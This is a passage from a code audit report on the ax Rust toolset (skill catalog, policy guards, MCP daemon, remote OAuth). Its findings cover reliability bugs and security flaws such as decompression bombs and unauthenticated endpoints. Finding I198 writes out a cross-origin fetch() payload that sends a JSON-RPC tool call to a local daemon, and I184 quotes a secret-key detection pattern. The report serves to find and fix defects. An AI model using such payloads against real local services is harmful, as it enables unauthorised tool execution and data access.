- **Problem:** `let end = window.find("</main>").unwrap_or(window.len().min(12_000)); let mut rest = &window[..end];` slices a &str at byte 12000 when the page has no </main> after 'Security Audits'. If that byte is inside a multi-byte character the slice panics.
- **Scenario:** skills.sh changes its markup (no <main>, or the audits block moves after it) and the page contains an em dash, a curly quote or an emoji around that offset. apply_skill_card panics on the thread that called attach_catalog_cards: the CLI search aborts and the web search request returns a 500 from a JoinError for every query that includes that skill.
- **Fix:** Walk back to a char boundary (as cap_text in audit.rs does) or use window.get(..end) with a fallback. Add a test with multi-byte content and no </main>.
- **Verifier:** search.rs:244-246: `window` starts at a char boundary (from find), but when there is no `</main>`, `end = window.len().min(12_000)` is a raw byte offset and `&window[..end]` panics if byte 12000 falls inside a multi-byte UTF-8 character. There is no is_char_boundary guard. The exact way the panic reaches the CLI and web search (abort, or a JoinError 500) was not traced, but the panic itself is real.

#### I183. Replace deletes the installed skill before the new one is fetched and never validates the result

`crates/ax-skill-catalog/src/wellknown.rs:78` · important · correctness · effort M · **CONFIRMED**

- **Problem:** With replace=true the existing skill directory is removed first, then files are downloaded one by one. Any fetch, size, or extraction error returns early and leaves a missing or half-written skill. The only post-check is that SKILL.md exists; its frontmatter name is never compared to the directory name. install.rs copy_skill has the same remove-then-write order at line 160.
- **Scenario:** User updates an installed well-known skill with --yes while the host returns 500 for the second file: the previous version is gone, the directory holds a partial copy, the lock file still records the old hash, and a retry without --yes reports 'already installed'.
- **Fix:** Materialize into a temp directory next to the destination, validate it (read_catalog_meta, name equals directory, size caps), then swap with rename and delete the old directory last. Use the same pattern in copy_skill.
- **Verifier:** wellknown.rs:74-80 calls remove_dir_all and create_dir_all before any fetch. Every later error (fetch at 86/104, the size check at 87, extraction, writes) returns with `?`, which leaves an empty or partial directory. The only post-check is that SKILL.md is a file (line 112); the frontmatter name is never compared. The lock is written only after success (ax-cli line 256 onward), so it keeps the old entry. A retry without --yes hits line 76 ('already installed') because the directory now exists. install.rs:160-172 has the same remove-then-write order, although its sources are read before the writes start.

#### I184. Broken guard directives and unreadable content fail open without any signal

`crates/ax-policy/src/guard.rs:193` · important · reliability · effort M · **CONFIRMED**

- **Problem:** GuardMatcher::parse drops a directive when the regex does not compile (`.ok()`), path_matches_glob returns false for an invalid glob, and the content checks are skipped when content is None or not valid UTF-8 (lines 115, 133). In each case the CRITICAL rule is silently not enforced.
- **Scenario:** A CRITICAL rule contains `guard: forbid-content: "/sk-[A-Z{10,}/"` (missing bracket). The directive vanishes, every write with a secret key is allowed, and nobody is told. Content with one invalid byte, or a call without content for a file that does not exist yet, also skips forbid-content and require-content.
- **Fix:** Return a parse result per directive and surface invalid ones as a violation (or at least as a warning field in GuardResult and at index time). For non-UTF-8 content use String::from_utf8_lossy for forbid checks. Report 'content not checked' in the result when content is absent.
- **Verifier:** GuardMatcher::parse (line 193-195) does Regex::new(..).ok(), so an invalid regex yields None and parse_guard_directives (line 272) drops the directive without any message. path_matches_glob (line 296) returns false on an invalid glob (unwrap_or(false)). The content checks at lines 115 and 133 use content.and_then(from_utf8 .ok()), so None or non-UTF-8 content skips both forbid and require. In MCP the content falls back to std::fs::read(&path).ok(), which is None for a file that does not exist yet and has no content param.

#### I185. One damaged line in policy-history.jsonl blocks every seed operation

`crates/ax-policy/src/history.rs:43` · important · reliability · effort M · **CONFIRMED**

- **Problem:** read_events returns InvalidData on the first line that does not parse. establish, leave_absent, note_written, note_removed and is_intentional_absence all call it and propagate the error. append_event uses writeln! on an unlocked file, which can issue more than one write call, so two processes (MCP server and CLI) can interleave a line. Every helper also re-reads and re-parses the whole file, so seeding N items costs N full reads, and the file grows without limit.
- **Scenario:** The CLI and the MCP server seed at the same time, or the process is killed during an append. The file now holds one torn line. From then on seed_ide_agent_workflow and seed_default_policy fail with an I/O error on every run until the user edits the file by hand.
- **Fix:** Skip unparseable lines with a warning. Build the full line (with newline) in a buffer and write it with one write_all call, under a file lock. Read the events once per seed run and pass the slice to the helpers.
- **Verifier:** read_events (history.rs:32-51) returns InvalidData on the first line that does not parse. establish, leave_absent and is_intentional_absence each re-read the whole file, and seed.rs (lines 358, 363, 470-471, 589, 601) and ide_seed.rs (lines 639-660) propagate the error with `?`. append_event uses writeln! on an unbuffered File, which issues separate write calls for the line and the newline. Two writers can therefore interleave even with O_APPEND, and a process killed mid-append leaves a line without its newline that the next append joins. Nothing truncates or rotates the file.

#### I186. A rule file that fails to parse is removed from the database by the same import

`crates/ax-policy/src/index.rs:158` · important · reliability · effort M · **CONFIRMED**

- **Problem:** import_one_policy_dir skips a file on read or parse error with only an eprintln (lines 151-167, 200-216). In ImportMode::Replace the skipped id is not in seen_rules, so prune_rules_hybrid deletes its row. PolicyIndexResult carries only two counters, so callers cannot see that anything was skipped.
- **Scenario:** A teammate saves .agents/rules/secrets.mdc with a YAML typo in the frontmatter. The next index in files mode (the default) deletes the CRITICAL secrets rule from policy_rules. ax_guard now allows what the rule forbade, and the MCP client sees a successful index.
- **Fix:** Add a `skipped: Vec<{path, reason}>` field to PolicyIndexResult and show it in status and preflight. For a file that existed before and now fails to parse, keep the previous row and mark it as stale instead of pruning it.
- **Verifier:** import_one_policy_dir uses continue after eprintln on read or parse failure (lines 151-167, and 172-175 for a stub). The id is never pushed to seen_rules. In ImportMode::Replace (files mode, lines 48-49 and 501), prune_rules_hybrid (line 748) deletes every row whose id is NOT IN keep and whose storage is not 'database', which removes that rule. PolicyIndexResult carries only rules_indexed and skills_indexed, so the caller is never told a file was skipped. The only exception is when the same id parses fine in another layer.

#### I187. In database mode one missing file-owned source makes ensure_policy_ready fail completely

`crates/ax-policy/src/index.rs:446` · important · reliability · effort S · **CONFIRMED**

- **Problem:** For every row whose effective storage is files, ensure_policy_ready does read_to_string(row.source_path) and returns the error with `?` (lines 446, 449, 475, 478). The same happens when the file's id changed. There is also one extra SELECT content_hash per row although the row was just listed.
- **Scenario:** Project default is database; one rule has `storage: files`. The user deletes or renames that .mdc file. Every later ensure_policy_ready call returns an I/O error, so ensure_policy_fresh in the MCP engine and `ax policy guard` fail until someone re-indexes by hand.
- **Fix:** On a missing or unparseable file, log it, keep the stored row (or disable it) and continue with the next row. Select content_hash in RULE_SELECT/SKILL_SELECT so the per-row query is not needed.
- **Verifier:** In the Database branch of ensure_policy_ready, every row with effective storage Files runs std::fs::read_to_string(row.source_path) with `?` (lines 446-447, 475-476). The same applies to parse_rule_file (448-449) and materialize_rule_stub (456). A changed id returns Err (450-453). A single missing or renamed file therefore fails the whole call until someone re-indexes. There is also a redundant per-row SELECT content_hash (458-463, 487-492) even though list_rules already returned the row.

#### I188. One unparsable pending file breaks the whole review queue, and the error drops the field detail

`crates/ax-policy/src/review.rs:51` · important · reliability · effort S · **CONFIRMED**

- **Problem:** list_pending returns Err on the first pending file that fails to read or parse, and maps the ValidationError to `AxError::Other(e.error)`, which is just `validation_failed` with no file name or field. show_pending and pending_diff are built on list_pending, so they fail too. The same `e.error` mapping is used in pack.rs (lines 330, 368, 412, 420) and in approve_pending.
- **Scenario:** A teammate pushes a pending rule with a frontmatter typo into .ax/policy/pending/rules. `ax policy review list`, the web review page and every diff now return only `validation_failed`; the other pending items cannot be listed or diffed until someone finds the bad file by hand.
- **Fix:** Collect per-item results: return valid items plus an `invalid` entry (path and format_validation(&err) text) for each bad file. Use format_validation and include the path wherever a ValidationError is converted to AxError.
- **Verifier:** review.rs:51-52 and 75-76 use `?` with map_err(|e| AxError::Other(e.error)) inside the loops, so the first unreadable or unparsable pending file aborts list_pending. field_err (parse.rs:516-523) sets error to the fixed string "validation_failed" and keeps the detail only in `fields`, which this mapping drops along with the path. show_pending (93-98) and pending_diff (241) both go through list_pending, so they fail as well.

#### I189. Zip members are decompressed without a size limit

`crates/ax-policy/src/zip_package.rs:1095` · important · reliability · effort S · **CONFIRMED** (also reported in security)

- **Problem:** Only the compressed upload is capped at ZIP_PACKAGE_MAX_BYTES (8 MiB). read_zip_map calls `file.read_to_end(&mut buf)` for every member with no per-entry or total limit, and restore_policy_zip parses the archive twice (line 979 and again inside preview_policy_zip at 981). lcs_ops then allocates an (n+1) x (m+1) table over the decompressed lines.
- **Scenario:** An 8 MiB deflate archive that expands to several gigabytes is uploaded to the web preview/restore endpoint; the ax web process allocates until it is killed, taking the MCP/web server down.
- **Fix:** Read each member through `file.take(limit + 1)` and fail when an entry or the running total exceeds a fixed budget (for example 16 MiB total, a few thousand entries). Parse once in restore and pass the map to a preview helper. Cap line counts before running the LCS diff.
- **Verifier:** zip_package.rs:1076-1098 read_zip_map does `file.read_to_end(&mut buf)` per member with no take()/size cap; the only guard is `bytes.len() > ZIP_PACKAGE_MAX_BYTES` on the compressed input (lines 474/906/976). restore_policy_zip calls read_zip_map at 979 and then preview_policy_zip(project_root, bytes) at 981, which parses the archive again. lcs_ops (667-670) allocates vec![vec![0; m+1]; n+1] over line counts. Reachable from ax-web/src/policy.rs:1667 and 1695 and from the CLI at policy.rs:1550/1565. A deflate bomb under 8 MiB therefore expands without limit in the web process.

#### I190. Async Sonar lifecycle functions block the runtime and run child processes with no timeout and inherited stdio

`crates/ax-quality/src/container.rs:784` · important · reliability · effort M · **CONFIRMED**

- **Problem:** ensure_sonar_live_with_log, start_sonar_container_with_log, stop_sonar_container_with_log and ensure_sonar_stack_online are async but call std::process::Command, std::thread::sleep (start retries, wait_for_postgres_sync up to 60 s) and the reqwest blocking client directly. No podman/docker invocation has a timeout. Calls made with `.status()` (start, stop, run, rm, network create at lines 409, 425, 520, 540, 618, 702) inherit the parent's stdout.
- **Scenario:** The web server streams an install over SSE: a tokio worker thread is blocked for a minute or more, stalling other requests on that worker. With a stopped podman machine `podman ps` can hang and the handler never returns. If the same code runs inside a stdio MCP server process, the container id printed by `podman run -d` or `podman start` goes to stdout and corrupts the JSON-RPC stream.
- **Fix:** Move the synchronous lifecycle into tokio::task::spawn_blocking (or use tokio::process::Command with tokio::time::timeout and tokio::time::sleep), set stdout/stderr to piped or null on every command, and give every CLI call a deadline.
- **Verifier:** ensure_sonar_live_with_log / start_sonar_container_with_log / stop_sonar_container_with_log / ensure_sonar_stack_online are async but run synchronous std::process::Command calls (find_container, start_sonar_stack, create_sonar_app_container), std::thread::sleep in start_container (container.rs:398) and wait_for_postgres_sync (up to 60 s, :601), plus the reqwest::blocking client in sonar_ping_fast (:343). None of these is wrapped in spawn_blocking: ax-web ship.rs:943-988 awaits them directly inside tokio::spawn tasks (ship.rs:698, :775/794), so a worker thread is blocked. No podman/docker call has a timeout. start/stop/rm/network create/run use .status() (lines 409, 425, 520, 540, 618, 702), so the child's stdout is inherited. The stdout path can be reached outside the web server: SonarClient::ensure_running (sonar.rs:175-211) calls start_sonar_stack, and ax-ship's pipeline calls it (pipeline.rs:229), which the MCP ax_ship tool reaches through ax_ship::evaluate_project (ax-mcp tools.rs:662). Inside a stdio MCP process, `podman start <name>` printing the name would write into the JSON-RPC stream.

#### I191. Install path force-removes an existing container that is not recognised as PostgreSQL-backed

`crates/ax-quality/src/container.rs:817` · important · reliability · effort M · **CONFIRMED**

- **Problem:** ensure_sonar_live_with_log calls remove_container_logged (`rm -f`) on any existing container with the configured name when sonar_stack_needs_postgres_upgrade is true. That check only looks for a `<name>-db` sidecar or a SONAR_JDBC_URL env var containing `postgresql`. ensure_sonar_stack_online reaches this automatically whenever the API is offline.
- **Scenario:** A user already runs their own `sonarqube` container with embedded H2, or with a database configured through sonar.properties or a compose file. The API is down for a moment, ax bootstrap runs, the container is removed and recreated on new volumes; H2 data that lived in the container layer is gone.
- **Fix:** Only replace containers ax created (label them at `run` time with e.g. `--label ax.managed=true` and check the label). For anything else stop with a message and require an explicit confirmation flag from the caller.
- **Verifier:** ensure_sonar_stack_online (container.rs:304-325) calls ensure_sonar_live_with_log whenever the API ping fails, with the container name defaulting to the generic 'sonarqube'. If that container exists, sonar_stack_needs_postgres_upgrade (503) returns true unless a '<name>-db' container exists or SONAR_JDBC_URL contains 'postgresql' (container_uses_postgres, 494). In that case the code runs remove_container_logged (`rm -f`, 819/541) and recreates the container with ax's own volumes. A user-managed container with H2, or with the database configured another way (sonar.properties, or a compose database service under a different name), is force-removed. The migration was meant for ax's own legacy containers, but nothing confirms that ax owns the container.

#### I192. One unreadable audit entry disables every audit brief

`crates/ax-skill-catalog/src/audit.rs:530` · important · reliability · effort S · **CONFIRMED**

- **Problem:** list_latest propagates any error from load_latest with `?`: a directory whose name fails require_one_skill (uppercase, underscore, a stray folder) or one latest.json that does not parse aborts the whole listing. store_report writes latest.json with a plain fs::write (line 501), so an interrupted write produces exactly such a file. ax-mcp tools.rs:881 uses `if let Ok(audits) = project_briefs(...)`, so the failure is silent. push_open additionally parses every report twice (list_latest, then load_latest again at line 870) on each call.
- **Scenario:** A report for a rule with an older, differently shaped JSON (or a truncated latest.json after a crash) sits in .ax/rule-audits. From then on project_briefs returns Err and no audit brief of any skill or rule is injected at preflight, with no message anywhere.
- **Fix:** In list_latest skip and log entries that fail to load instead of returning Err; write reports through a temp file plus rename; have push_open iterate full reports once.
- **Verifier:** list_latest line 530 uses `load_latest(root, &name)?`. load_latest calls require_one_skill, which calls validate_skill_name and rejects uppercase and underscores. It also calls serde_json::from_str with `?`, so one bad directory or one bad latest.json aborts the whole listing. store_report line 501 writes latest.json with a plain fs::write, not atomically. push_open propagates the error through project_briefs, and ax-mcp tools.rs:881 throws it away with `if let Ok(audits)`. push_open also calls load_latest again for each summary (line 870), so every report is parsed twice.

#### I193. git clone and git push run with no timeout and with terminal prompts enabled

`crates/ax-skill-catalog/src/remote.rs:148` · important · reliability · effort S · **CONFIRMED** (also reported in security)

- **Problem:** git_clone, git_rev and git_publish use Command::output() with inherited stdin and no deadline. Nothing sets GIT_TERMINAL_PROMPT=0 or a non-interactive askpass.
- **Scenario:** The web UI installs from a private or mistyped GitHub repository. git asks for a username on the server's terminal (or waits on a credential helper); the spawn_blocking task never returns and the request hangs until the server is restarted. A stalled network transfer has the same effect.
- **Fix:** Set stdin to null, env GIT_TERMINAL_PROMPT=0 (and GCM_INTERACTIVE=never), and run through a helper that kills the child after a deadline, as sonar.rs does.
- **Verifier:** git_clone, git_rev and git_publish (remote.rs:141-203) use Command::output() with no deadline and no GIT_TERMINAL_PROMPT=0 or GIT_ASKPASS. They run from web handlers inside spawn_blocking (for example publish_blocking at skill_catalog_api.rs:465-467). A 401 from a private or mistyped HTTPS repo makes git prompt on the controlling terminal, and a stalled transfer blocks with no limit, so the request hangs.

#### I194. Archive and file-list installs have no uncompressed size cap

`crates/ax-skill-catalog/src/wellknown.rs:143` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The 25 MiB cap is applied to the downloaded archive only. extract_zip streams each entry with std::io::copy without a limit, extract_tar_gz reads each entry fully into a Vec with read_to_end (line 174), and the `files` branch (line 100) accepts any number of entries of up to 25 MiB each. COPY_MAX_BYTES is never applied to what is written.
- **Scenario:** A 25 MiB zip or tar.gz with highly compressible entries expands to many gigabytes: the zip fills the disk, the tar path allocates a multi-gigabyte Vec and the process is killed. An index with 100000 `files` entries downloads without bound.
- **Fix:** Track total bytes written across entries and stop at COPY_MAX_BYTES (wrap the reader in `take(remaining + 1)`), stream tar entries to disk instead of read_to_end, and cap `skill.files.len()` at COPY_MAX_FILES.
- **Verifier:** COPY_MAX_BYTES is checked only on the downloaded bytes (wellknown.rs:87), and http_bytes caps each download at 25 MiB after reading the full body. extract_zip copies each entry with std::io::copy with no limit (line 143). extract_tar_gz uses read_to_end into a Vec (line 174). Both cap only the entry count (COPY_MAX_FILES). The files branch (lines 100-110) has no count cap and no total-byte cap, so each entry can be up to 25 MiB. Decompression bombs and unbounded file lists are therefore not limited.

#### I195. Files-mode import rewrites every row on every call and opens global.db for an unused parameter

`crates/ax-policy/src/index.rs:177` · important · performance · effort M · **CONFIRMED**

- **Problem:** import_policy_from_files upserts every rule and skill with updated_at = now_ms() without comparing content_hash, outside a transaction. matcher::policy_generation includes updated_at, so each import invalidates the matcher cache even when nothing changed. Line 88 opens a new SQLite pool on ~/.ax/global.db through global_level::load_default and passes the result to a parameter named `_global` that is never read (line 128). The call also runs the legacy migration, the leak scan and a full parse of all layers each time.
- **Scenario:** In files mode ensure_policy_ready, which the MCP engine calls from ensure_policy_fresh, performs N writes plus a global.db open per call. The next preflight reloads all rule and skill bodies because the generation string changed. A reader between the upserts and the prune sees a half-updated policy.
- **Fix:** Skip the upsert when the stored content_hash and scope are equal, wrap upserts and prune in one transaction, and remove the `_global` parameter together with the load_default call.
- **Verifier:** index.rs:88 calls global_level::load_default(), which opens a fresh SqlitePool on ~/.ax/global.db when the file exists (global_level.rs:193-204). The result goes to `_global`, which import_one_policy_dir never reads (line 128). In Files mode, ensure_policy_ready (index.rs:499-501) calls import_policy_from_files(Replace) every time, and engine.ensure_policy_fresh calls it on every policy tool (ax_preflight, ax_rules, ax_skill, ax_guard, ax_status: server.rs:342, invoke.rs:25). Each pass runs migrate_legacy_policy_to_agents and agents_share_violations and calls upsert_rule/upsert_skill with now_ms() and no content_hash check. Database mode does have that check (lines 458-466). policy_generation (matcher.rs:34-35) concatenates updated_at, so the matcher cache is invalidated on every call. The upserts and the prune run without a transaction, so a concurrent reader can see a half-updated policy.

#### I196. Archive extraction, process handling and gate logic have no tests

`crates/ax-skill-catalog/src/wellknown.rs:185` · important · tests · effort M · **CONFIRMED**

- **Problem:** The only wellknown test covers the plain `files` branch. extract_zip, extract_tar_gz, the replace branch, path refusal and size caps are untested. In sonar.rs run_command_with_timeout, fetch_quality_gate_for_key (NONE/WARN mapping, non-200 handling) and key selection in fetch_quality_gate_inner have no test, and groups_dirty_files_per_repo asserts only a substring. remote.rs tests only negative vetted_download cases, one of which ([::1]) passes through a DNS failure rather than the IP check.
- **Scenario:** The absolute-path tar entry, the pipe deadlock and the gate key mismatch reported here all live in code paths without a single test, so they were not caught and a fix can regress unnoticed.
- **Fix:** Add tests that build small in-memory zip and tar.gz archives (normal, `..`, absolute, oversized); a test that runs a child writing more than 64 KiB to stdout through run_command_with_timeout; and gate tests against a local mock HTTP server bound to port 0.
- **Verifier:** wellknown.rs tests module (line 180-199) has only materializes_named_files, which exercises the `files` branch via a closure; extract_zip (L123), extract_tar_gz (L148), the replace path and the size/path refusals have no tests, and there is no crates/ax-skill-catalog/tests dir. sonar.rs tests (L925-1006) cover only build_inclusions, resolve_rel_path and build_scan_targets*; nothing calls run_command_with_timeout (L696), fetch_quality_gate_for_key (L620) or fetch_quality_gate_inner (L576) from a test, and groups_dirty_files_per_repo checks only inclusions.contains("Foo.cs")/("Bar.cs"). remote.rs has one test, all negative cases. For "https://[::1]/index.json", Url::host_str() returns "[::1]" with brackets, so name.parse::<IpAddr>() fails and the error comes from to_socket_addrs on "[::1]" (a resolution failure), not from private_ip. Every part of the claim matches the code.

#### I197. Fetch, git and HTTP helpers exist twice, and the CLI copy has no address vetting

`crates/ax-skill-catalog/src/remote.rs:16` · important · maintainability · effort S · **CONFIRMED**

- **Problem:** fetch_source, fetch_index, git_clone, git_rev, git_publish, http_text, http_bytes and encode in remote.rs are duplicated almost line for line in crates/ax-cli/src/commands/skill_catalog.rs (lines 300-377 and 750-851). The copies have already diverged: the CLI http_bytes uses reqwest::blocking::get with no vetted_download and no redirect policy. telemetry.rs has a third copy of encode.
- **Scenario:** A fix to the SSRF guard, the git argument handling, or the size cap is made in remote.rs and the web path is protected, while `ax skill add` keeps the old behavior unnoticed.
- **Fix:** Delete the private copies in ax-cli and call the ax_skill_catalog exports (the web API already does). Keep one percent-encoding function in the crate.
- **Verifier:** crates/ax-cli/src/commands/skill_catalog.rs:750-851 repeats git_clone, git_rev, git_publish, http_text, http_bytes and encode almost line for line, and telemetry.rs:13 has a third encode. The CLI http_bytes (820-837) calls reqwest::blocking::get directly, with no vetted_download and the default redirect policy, so it has already drifted from remote.rs's guarded version.


### ax-mcp, remote MCP, ax-admin (27)

#### I198. TCP fallback daemon accepts unauthenticated JSON-RPC from any local process or web page

`crates/ax-mcp/src/daemon.rs:467` · important · security · effort M · **PLAUSIBLE**

- **Problem:** run_tcp_daemon listens on 127.0.0.1 with no token or peer check, and serve_session answers a parse error for a bad line and keeps reading (lines 551-568). Any local user can connect and call every tool for the project. Because unparseable lines are skipped, an HTTP request whose body contains a JSON-RPC line is executed too. On Linux a second local user can force this mode by pre-creating the predictable /tmp/ax-<hash>.sock path (sticky /tmp makes the daemon's remove_file and bind fail) when the in-project socket path is too long.
- **Scenario:** The daemon runs in TCP mode. A web page the developer has open sends `fetch('http://127.0.0.1:<port>/', {method:'POST', mode:'no-cors', body:'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"ax_remember",...}}\n'})` across a port scan. The header lines get parse errors; the body line runs and writes a memory (or triggers ax_index / ax_policy_capture). A local user on a shared host connects with nc and reads source through ax_node.
- **Fix:** Put a random token in daemon.json (file mode 0600) and require it as the first line of every TCP session before the hello; close the connection on the first line that is not valid JSON-RPC. Prefer a socket in a private 0700 directory ($XDG_RUNTIME_DIR or a per-user dir) over the shared temp dir.
- **Verifier:** run_tcp_daemon binds 127.0.0.1:0 and serve_session performs no token or peer check; unparseable lines get a PARSE_ERROR reply and the loop continues, so a JSON-RPC line embedded after HTTP headers would be executed. Socket fallback is real: daemon_socket_candidates returns only the temp-dir path when the in-project path exceeds 100 chars, and tmpdir_socket_path uses std::env::temp_dir() (/tmp on Linux, per-user $TMPDIR on macOS, so the shared-host vector is Linux-only). The browser vector depends on browser Private Network Access rules and on finding the random port; the local-user vector requires TCP mode to be active. Mechanism holds, exploitability not fully established.

#### I199. Unauthenticated callers can exhaust the built-in OAuth pending-request and client-registration capacity

`crates/ax-mcp/src/remote/oauth.rs:281` · important · security · effort M · **CONFIRMED**

- **Problem:** /oauth/authorize and /oauth/register need no authentication and have only global caps (128 pending requests for 10 minutes, 512 clients, cleanup of unused clients after 24 h). The native client id is `ax-native-` + sha256(public origin)[..24] (line 66), so anyone can compute it. There is no per-client or per-address limit and no eviction.
- **Scenario:** A script issues 128 GET /oauth/authorize requests with the derivable native client id every 10 minutes: every real sign-in fails with 'Pending authorization capacity reached' and the owner's approval list is filled with 128 look-alike 'Ax native client' requests. 512 POST /oauth/register calls block dynamic client registration for 24 hours.
- **Fix:** Cap pending requests per client id and per source address, evict the oldest pending request instead of refusing new ones, rate-limit both endpoints (tower layer), and shorten the cleanup window for clients that never completed a flow.
- **Verifier:** remote/oauth.rs register (L233-259) and authorize (L270-285) have no auth and no per-client or per-address limits. The only limits are global: COUNT(*) of pending requests is capped at 128, those requests expire after now()+600, and the client count is capped at 512 (non-native clients with no requests are deleted after 86400 s). auth.rs:90 always creates the native client, and its id format!("ax-native-{}", hash(origin)[..24]) can be derived from the public origin. Native redirects only need to be loopback with /callback, and the resource is the public origin/project URL. So a script can keep the pending table full, which makes real sign-ins fail with 'Pending authorization capacity reached'. No rate-limit layer exists anywhere in ax-mcp.

#### I200. Every request with an axc_ token opens and re-initializes the global database, before auth and before the concurrency limit

`crates/ax-mcp/src/remote/server.rs:301` · important · security · effort S · **CONFIRMED**

- **Problem:** authorize() calls ax_global_db::open_and_init for any bearer token starting with `axc_`. open_and_init creates a new SQLite pool and runs initialize_schema each time (crates/ax-global-db/src/lib.rs:46-50). This runs for unauthenticated callers and before `state.concurrency.try_acquire_owned()` (line 408), so it is not bounded by the 16-request limit.
- **Scenario:** An anonymous client floods POST /projects/x/mcp with `Authorization: Bearer axc_junk`. Each request opens a pool, runs schema DDL against the shared global DB and drops the pool; legitimate requests contend on the SQLite write lock and file descriptors. Legitimate client-token users also pay this cost on every call.
- **Fix:** Open the global pool once at startup and keep it in RemoteState (the catalogue pool from serve_on already exists); authenticate with that pool. Acquire the concurrency permit before any database work.
- **Verifier:** authorize() (server.rs:294-306) calls ax_global_db::open_and_init for any bearer token that starts with `axc_`, before the token is authenticated. open_and_init (global-db lib.rs:46-50) opens a new pool and runs initialize_schema on every call. post() acquires the concurrency permit only after authorize returns (line 408), so these calls are not bounded by the 16-request limit. A valid client token pays the same cost on every request.

#### I201. Session and request limits are global, so one principal can lock everyone out

`crates/ax-mcp/src/remote/server.rs:468` · important · security · effort M · **CONFIRMED**

- **Problem:** MAX_SESSIONS (128) is counted across all principals and projects with a 30-minute TTL refreshed by any request; there is no per-principal cap. The 16 global request permits are likewise shared, and a call waiting up to 30 s for its own busy session lock (line 545) keeps its permit while waiting.
- **Scenario:** A read-only principal sends `initialize` 128 times (each also builds a McpEngine): every other user gets 429 'Too many active MCP sessions' for as long as the attacker pings its sessions. Or the same principal fires 16 parallel calls at one session that is busy for 120 s: all 16 global permits are held for 30 s and other tenants get 429 'Server is busy'.
- **Fix:** Track sessions per principal id (e.g. max 8, evict that principal's oldest), add a per-principal semaphore in front of the global one, and take the session lock with try_lock/short wait before acquiring the global permit.
- **Verifier:** MAX_SESSIONS=128 (server.rs:24) is checked against the global sessions map at line 468, with no per-principal count. Each initialize builds a McpEngine before that check. The 30-minute TTL is refreshed on every request (line 524). The 16-permit semaphore is global (line 121), and the permit taken at line 408 stays held while the request waits up to 30 s for its session lock (line 545). One principal can therefore use up all sessions or all permits for every tenant.

#### I202. A failed check after sign-in, and removing a connection, revoke tokens that `ax mcp remote` shares

`crates/ax-admin/src/server.rs:858` · important · correctness · effort M · **CONFIRMED**

- **Problem:** complete_login calls drop_unused_sign_in for any probe error, including Timeout/Unreachable/Busy, and that calls LoginBackend::logout(url) when no saved ax-admin connection uses the address. remove_connection (line 719) does the same. ax_remote_client::client::logout removes the credential entry keyed by URL and calls the provider's revocation endpoint; that entry is the one `ax mcp remote login` uses. The code is careful about this for cancelled attempts (leftovers) but not here.
- **Scenario:** A developer's IDE uses `ax mcp remote` for https://ax.example.com/projects/app/mcp. They add the same address in ax-admin with browser sign-in; the tools/list probe times out once. complete_login answers 'failed' and logs the address out: the refresh token is revoked and the IDE's remote MCP stops working until they sign in again. Removing the ax-admin connection later has the same effect.
- **Fix:** On a probe failure that is not Rejected/Forbidden keep the attempt pending so the user can retry instead of dropping the tokens. Before logout, check whether the credential predates the attempt (or is registered for the CLI) and in that case only forget ax-admin's connection. State in the remove dialog when the sign-in is shared.
- **Verifier:** complete_login (server.rs ~856-860) calls drop_unused_sign_in on any probe error, and that calls logins.logout(url) when sign_in_is_used is false; remove_connection (line ~717-720) does the same for OAuth. BrowserLogin::logout (login.rs:90) is ax_remote_client::client::logout, which removes the URL-keyed credential entry (credentials::remove(&url)) and posts the refresh token to the revocation endpoint. That store is shared with `ax mcp remote login`, so a transient probe failure or removal in ax-admin revokes the tokens the IDE's remote proxy uses. drop_leftover_sign_in explicitly avoids touching CLI tokens, but drop_unused_sign_in does not.

#### I203. Any error from the socket daemon, even after hours of serving, starts a second TCP daemon in the same process

`crates/ax-mcp/src/daemon.rs:317` · important · correctness · effort S · **CONFIRMED**

- **Problem:** run_daemon falls back to run_tcp_daemon whenever run_socket_daemon returns Err. That function returns Err not only when no socket can be bound but also when `listener.accept().await?` (line 445) or the Windows `server.connect().await?` / pipe re-create fails later. The fallback then runs start_daemon_core again: a second file watcher, second lifecycle with its own idle timer and client counter, second database check, a second liveness child and a new, empty McpEngine, while tasks of the first engine are still serving connected clients.
- **Scenario:** The daemon hits the file-descriptor limit; accept returns EMFILE. The accept loop ends, the process logs 'socket daemon unavailable; falling back to TCP', rewrites daemon.json with a TCP port and starts a second engine. Existing clients keep using engine 1, new ones use engine 2, and the new lifecycle (0 clients) arms a 5-minute idle exit that kills the process under the still-connected windows.
- **Fix:** Separate 'could not bind' from 'failed while serving': return a distinct error (or do the bind in run_daemon) and fall back to TCP only for the former. In the accept loops, log and continue on transient errors (EMFILE, ECONNABORTED) with a short sleep instead of returning.
- **Verifier:** daemon.rs:315-324 run_daemon falls back to run_tcp_daemon on any Err from run_socket_daemon. In run_unix_socket_daemon the accept loop uses `listener.accept().await?` (line ~445), so a late accept error (e.g. EMFILE) returns Err after serving. run_tcp_daemon then calls write_daemon_info with a TCP port, start_daemon_core again (second background services, watchers, DB check, ctrl_c handler) and builds a new McpEngine, while spawned tasks still hold the first engine/lifecycle Arcs. The new lifecycle's arm_idle (lines 174-189) fires with client_count()==0 and calls std::process::exit(0), which kills clients still connected to the first engine.

#### I204. Daemon lock file is created empty then written; an unreadable lock is deleted as stale

`crates/ax-mcp/src/daemon_lock.rs:51` · important · correctness · effort M · **CONFIRMED**

- **Problem:** try_acquire_daemon_lock opens the pid file with create_new and writes the JSON afterwards. clear_stale_daemon_lock (line 80) removes the file whenever read_lock_info returns None and no expected pid is given, and acquire_daemon_lock_or_exit calls it with None both before each attempt and for `Taken { existing: None }`. A file that exists but is still empty is therefore treated as stale. In addition DaemonLifecycle::shutdown (daemon.rs:252-256) and restart_daemon remove daemon.json and the lock without checking that they belong to the calling process, and write_daemon_info / rewrite_lock_socket_path write in place (non-atomic).
- **Scenario:** Two IDE windows start at once and each proxy spawns a daemon. Daemon A creates daemon.pid (empty). Daemon B gets AlreadyExists, reads an empty file, calls clear_stale_daemon_lock(None), deletes A's lock and acquires its own. Both run: B unlinks and rebinds the socket, both open .ax/ax.db with their own engine and file watcher. When orphaned A idles out after 5 minutes its shutdown deletes B's daemon.json and lock, so the next proxy starts a third daemon.
- **Fix:** Write the lock body to a temp file and publish it with hard_link/rename-no-replace (or hold an OS advisory lock on the file for the daemon's lifetime). Never delete a lock that cannot be parsed unless it is older than a few seconds. In shutdown/release, remove daemon.json and the lock only when their pid equals std::process::id(). Write daemon.json via temp file + rename.
